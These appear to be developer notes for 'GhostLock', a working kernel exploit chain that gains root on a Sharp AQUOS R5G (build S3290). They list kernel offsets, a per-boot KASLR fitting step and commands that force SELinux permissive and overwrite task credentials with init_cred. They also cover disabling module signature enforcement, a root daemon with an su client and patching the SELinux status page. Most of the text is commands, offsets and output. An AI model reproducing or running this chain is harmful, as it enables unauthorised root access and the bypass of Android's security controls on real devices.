# GhostLock adapter notes — SH-51A (AQUOS R5G, build S3290)

Target:

```
Linux version 4.19.125-perf (S3290 / 03.00.06, banagher / SM8250)
```

The `aquos_r5g` target in this tree was written against the S2011 build of the
same kernel. These notes record what was measured on S3290 and what had to be
changed for the chain to run there.

## Offset table

`src/devices/aquos_r5g/target.h` was re-checked against the real image
(`/proc/kallsyms` dumped at runtime, then mapped to image offsets by
subtracting `_head`). Result:

- **`.data` is byte-identical to S2011.** `init_cred 0x27ab4d0`,
  `init_task 0x279bec0`, `init_uts_ns 0x279bc68`, `empty_zero_page 0x2a0f000`,
  `root_task_group 0x2a15d40`, `sysctl_bootid 0x2aa9a4c`,
  `kptr_restrict 0x279b790`, `nfulnl_logger 0x2792270` — all delta 0.
  The chain only touches `.data`, which is why the table transfers as-is.
- **`.text` is shifted by `+0x2bc8`** relative to the S2011 dump, `.rodata` by
  `+0x2d0` / `+0xb40`, and the `ashmem` family by `+11208`. Anything that
  depends on a function offset has to be re-derived; do not reuse the S2011
  values.
- `_etext 0x1580000`, `__end_rodata 0x1fc6000`, `rtic_mp 0x1a80000` matched the
  values predicted from the reconstructed kernel.

The arm64 `Image` in `boot_a` has `text_offset = 0x80000`, so image file offset
equals the symbol offset the table uses.

## KASLR slide is not stable across boots

This is the one thing that breaks the chain silently. The slide differs on
every boot (observed `0x1e74800000`, `0x1f0d000000`, `0x247b000000`). A stale
slide makes `task->cred` resolve to an unrelated address and the write lands in
random memory, which panics.

Re-fit on every boot and check the result:

```sh
S=$(./ghostlock --fit)                      # e.g. 0x247b000000
```

`--fit` was validated by taking `_head` from `/proc/kallsyms` and subtracting
`KIMAGE_TEXT_BASE`; the two agree exactly.

## Chain

```sh
# 1. SELinux -> permissive, leaving selinux_state.initialized intact.
#    Skipping this still lands uid 0, but the process ends up in the kernel
#    domain and is denied capability{setuid,setgid} and fd{use}, so it can
#    neither change its uid nor print anything.
KASLR_SLIDE=$S STACK_PARENT_WRITE=1 STACK_VALUE_OFF=0x2a20000 \
  STACK_TARGET_OFF=0x31b6000 ./ghostlock --stack-probe

# 2. task->cred = init_cred
KASLR_SLIDE=$S ./ghostlock --root-write 'id'
```

Step 1 writes a *value*, not zero, because `selinux_state` is:

```
+0 disabled   +1 enforcing   +2 checkreqprot   +3 initialized   +4 policycap[6]
```

`initialized` must stay non-zero (see below), and `enforcing` must be zero. For a
kernel address that means bytes 0 and 1 are zero and byte 3 is not — a
64K-aligned image offset, since `KIMAGE_TEXT_BASE + slide` is itself 64K-aligned.
`0x2a20000` is inside `__log_buf`, so the collateral store that the parent-write
shape performs only dirties the kernel log. `STACK_VALUE_OFF` takes the value as
an image offset so it follows the slide; a fixed absolute address cannot.

## Running it

`scripts/root.sh` does the steps above (fit, SELinux, status page, cred) and
nothing else:

```sh
adb push ghostlock /data/local/tmp/ghostlock
adb push scripts/root.sh /data/local/tmp/root.sh
adb shell 'chmod 755 /data/local/tmp/root.sh /data/local/tmp/ghostlock'

adb shell '/data/local/tmp/root.sh'              # id
adb shell '/data/local/tmp/root.sh "ls -l /data"'
adb shell '/data/local/tmp/root.sh -i'           # interactive shell
```

It re-fits the slide on every run, so it is safe to call after a reboot. It
aborts before the cred write if the SELinux step did not take, rather than
leaving a uid-0 process that cannot do anything. Set `GHOSTLOCK` to point at a
binary somewhere other than next to the script.

Treat a root session as a short window and reboot when done; nothing here is
persistent.

## su for other processes

`root.sh` leaves a root daemon behind, and `scripts/su.c` is its client:

```sh
adb push sud su install-su.sh /data/local/tmp/
adb shell 'chmod 755 /data/local/tmp/{sud,su,install-su.sh}'
adb shell '/data/local/tmp/root.sh -d'        # starts the daemon
adb shell '/data/local/tmp/install-su.sh'     # puts su in $PATH
adb shell 'su'                                # root shell
```

A **setuid binary cannot do this job here.** Android clears the capability
bounding set for shell and app processes:

```
CapBnd: 00000000008000c0      # only SETGID, SETUID, SYS_NICE
```

so an exec of a setuid-root file does give `euid=0`, but with `CapEff=0` — a
uid-0 process that still cannot read another owner's files, mount, or insmod.
Measured on this unit by installing a setuid binary on a tmpfs and running it
from `adb shell`.

The daemon works because it is forked from the exploit's child, which has
`cap_eff=0xffffffff`; capabilities are inherited, not granted. It listens on the
abstract socket `@kagerou_su`, checks the peer's uid with `SO_PEERCRED` against
`/data/adb/su/allowlist` (uid 0, 1000 and 2000 always allowed), runs the argv it
was given, and streams stdout/stderr back followed by a 4-byte exit status.

Limits worth knowing:

- The daemon dies at reboot, like everything else here. `root.sh -d` brings it
  back in about four seconds.

### Getting `su` onto PATH

`/` is ext4 mounted `ro`, and writing into it would fail dm-verity on the next
boot, so `install-su.sh` does not touch the partition. It mounts an overlayfs
over `/system` with the upper layer in `/data/adb/ovl/upper` and copies `su`
into `upper/bin/`. Only that one file is added; every other path resolves
straight through to the real `/system`. `adb shell` and anything else in the
shell mount namespace then see `/system/bin/su`.

Nothing on disk changes and the mount disappears at reboot, which matches the
permissive state — both are gone together, so you never end up with a `su` that
cannot work. zygote and app processes live in their own mount namespace and will
not see the overlay; they are supposed to reach the daemon through
`@kagerou_su` instead (that is what a manager app would do).

To undo it in the running session: `su -c 'umount -l /system'`.

### Interactive shell

`su` with no arguments asks the daemon for a pty and runs `/system/bin/sh -i` on
the slave side, so line editing, `^C`/`^Z` and job control behave like a normal
root shell. The client puts its own tty in raw mode first; without that both
ttys echo and `^C` would kill the client instead of the remote job.

`su -c '...'` keeps the old pipe path, and stdin is still forwarded, so
`echo x | su -c cat` works.

## KernelSU module: loads, then panics

The tree ships `kernelsu.ko` + `ksud` + a manager APK, and the intended path is
KernelSU-Next as an LKM. It does not work on this build. What was tried, in the
order the app does it:

1. patch the module's 199 undefined symbols to `kbase + offset` from
   `ksu_syms.tsv` (`scripts/patch_ko.py`, offline equivalent of `ElfPatch.java`);
2. write `sig_enforce = 0` (`0x27b9558`) — required, `CONFIG_MODULE_SIG_FORCE=y`
   and the module is unsigned;
3. install the manager APK, then `insmod kernelsu_r5g.ko allow_shell=1`.

The module loads — it appears as `kernelsu(OE+)` in `/proc/modules` — and then
dies in its own init:

```
Unable to handle kernel NULL pointer dereference at virtual address 0
Internal error: Oops: 86000005 [#1] PREEMPT SMP
Modules linked in: kernelsu(OE+) ...
Process insmod (pid: 3743)
pc :           (null)
lr :           (null)
```

`pc = lr = 0` is a call through a function pointer that was never set. Reproduced
twice, including with the manager installed first (the app installs it before
loading so the module can find and crown it). Note this is not the patching: the
`.data` and `.text` offsets in `ksu_syms.tsv` match this kernel exactly (delta 0
on every symbol checked), so the module was built for this very build.

The module's own `ksu_r5g_stage` also reads `task_struct` at fixed offsets
(`[SP_EL0+0x628]`, `+0x7e0`) and opens `/data/local/tmp/ksu_boot.log`; it is a
device-specific adaptation, and whatever it expects after that is missing here.
Without its source this is not debuggable by inspection — the practical fix is to
build KernelSU-Next from source against `android_kernel_sharp_msm4.19-r` with
`SH-51A-S3290-config.txt`, not to reuse the 908SH module.

Until then, `sud` + `su` above is the working substitute: no per-app manager UI,
but a real uid-0 execution channel for anything that can exec the client.


## Why not just zero `selinux_state`

Zeroing eight bytes at `selinux_state` also clears `initialized`, and that takes
the framework down about ten minutes later:

```
SELinux: security_sid_to_context_core: called before initial load_policy on unknown SID 1403
binder: 4287:4287 transaction failed 29201/-22, size 88-0 line 3250
```

binder converts the sender's SID to a context string for every transaction that
crosses a security boundary; with `initialized` false that conversion returns
`-EINVAL`, so every such transaction fails, `system_server` and `zygote64` die,
and the panel goes black while the kernel keeps running. Property service also
stops authorising `sys.powerctl`, so `adb reboot`, `/system/bin/reboot` and
`svc power reboot` all fail — recover with the power button (~12 s) or, while a
root session is still alive, `echo b > /proc/sysrq-trigger`.

With the value write above, `initialized` stays set, the policy engine keeps
working and the framework survives: `enforce` reads 0, `dmesg` shows no
`initial load_policy` errors, and `system_server` / `zygote64` stay up with no
binder failures.

## `enforce` reading 0 is not enough: the status page

`/sys/fs/selinux/enforce` is not what most processes ask.  `libselinux`'s
`selinux_status_open()` mmaps `/sys/fs/selinux/status` once and then answers
`selinux_status_getenforce()` out of that page, and the page is a separate copy
of the flag:

```
+0x0 u32 version        +0x4 u32 sequence
+0x8 u32 enforcing      +0xc u32 policyload      +0x10 u32 deny_unknown
```

The only writer is `sel_write_enforce()` -> `selinux_status_update_setenforce()`,
and it only runs when the value actually changes.  Writing 0 into
`selinux_state.enforcing` behind SELinux's back — which is what the chain does —
leaves the page saying 1, so `getenforce` and `security_getenforce()` report
permissive while adbd, `system_server` and `installd` keep behaving as if the
kernel were enforcing.  Both fields have to be zeroed.

`ghostlock --status-page` does it, and `root.sh` runs it as step 4 (after the
cred write, because the perf breakpoints need CAP_SYS_ADMIN):

```
[*] status page: version=1 seq=0 enforcing=1 policyload=0 deny_unknown=1
[*] kaslr_base = 0xffffff9410280000 (slide 0x1408200000)
[*] status: samples page=2 pfn=1 (ip 0xffffff94106b6564 / 0xffffff94106a39c8)
[*] status: page=0xffffffbfbb1ac1c0 pfn=0x346b07 vmemmap=0xffffffbfae000000 memstart=0xffffffd480000000
[*] status: phys=0x346b07000 direct=0xffffffeec6b07000 target=0xffffffeec6b07008
[*] write 2/2: status_page->enforcing <- 0
[*] after: version=1 seq=0 enforcing=0 policyload=0 deny_unknown=1
[+] status page and selinux_state agree: permissive
```

### Getting the page's address

The page comes from `alloc_page()`, so it has no symbol and no offset: the only
way in is `selinux_state.ss->status_page`.  Two perf execution breakpoints read
it out of the kernel's own registers, triggered by one `mmap()` of the status
file:

| breakpoint | offset | register |
| --- | --- | --- |
| `selinux_kernel_status_page+0x24` (`cbnz x20`) | `0x436564` | `x20` = `ss->status_page` |
| `sel_mmap_handle_status+0x68` (`bl remap_pfn_range`) | `0x4239c8` | `x2` = `page_to_pfn(page)` |

The trap is taken *before* the instruction, so both values are already loaded.
Kernel breakpoints are per-CPU (`perf_event_open(..., pid=-1, cpu=0, ...)`),
hence the pin to core 0.  `samples page=2 pfn=1` is normal: the `open()` and the
`mmap()` both pass the first breakpoint.

Taking the pfn from the kernel rather than computing it matters, because
`memstart_addr` on this device is **not** the start of RAM:

```
memstart_addr = 0xffffffd480000000        (= -174 GiB)
__phys_to_virt(x) = (x - memstart_addr) | PAGE_OFFSET
```

so the linear map sits 174 GiB above `PAGE_OFFSET` and a 12 GiB device has pages
at `0xffffffec00000000`..`0xfffffffb80000000`.  `--status-page` derives
`memstart_addr` from the two measured values instead of assuming it
(`vmemmap = page - pfn*64`, then `VMEMMAP_START - vmemmap`), and refuses to write
unless the pfn is below 16 GiB and the result is a linear address.

**Do not trust `P0_PHYS_OFFSET` / `data_addr()` / `direct_to_page()` in this
tree on S3290.**  They assume `PHYS_OFFSET == 0x80000000`, so they land
`0x2c00000000` (176 GiB) below the real alias.  Nothing in stack mode uses them
(`do_stack_write()` is fed canonical image addresses, `kaslr_base + off`), which
is why the chain works anyway — but a heap-mode run would write through a wrong
alias.

`scripts/bpstat.c` (`make bpstat`) is the same read primitive without the write
chain, for re-measuring after an OTA.

## Do not use `STACK_CHILD_TARGET` here

The child-node form makes the rb-tree fixup store the parent pointer into the
target as a second effect. On this kernel the extra store hits `cred->usage`
and the following rebalance panics. `STACK_PARENT_WRITE` writes exactly one
value and is what `run_root_write()` now uses.

## Build

```sh
export ANDROID_NDK_HOME=/path/to/android-ndk
cd poc && make          # API=35 by default, override with make API=34
```

Two build fixes were needed and are in this branch: `SRCS` was missing
`src/core/kstack.c`, and the prebuilt toolchain path was hardcoded to
`linux-x86_64`.

## Non-persistent

This is a runtime write into kernel memory. Nothing is written to any
partition, the bootloader stays locked and verified boot is untouched; a reboot
restores SELinux to enforcing and the slide changes, so the chain has to be run
again.
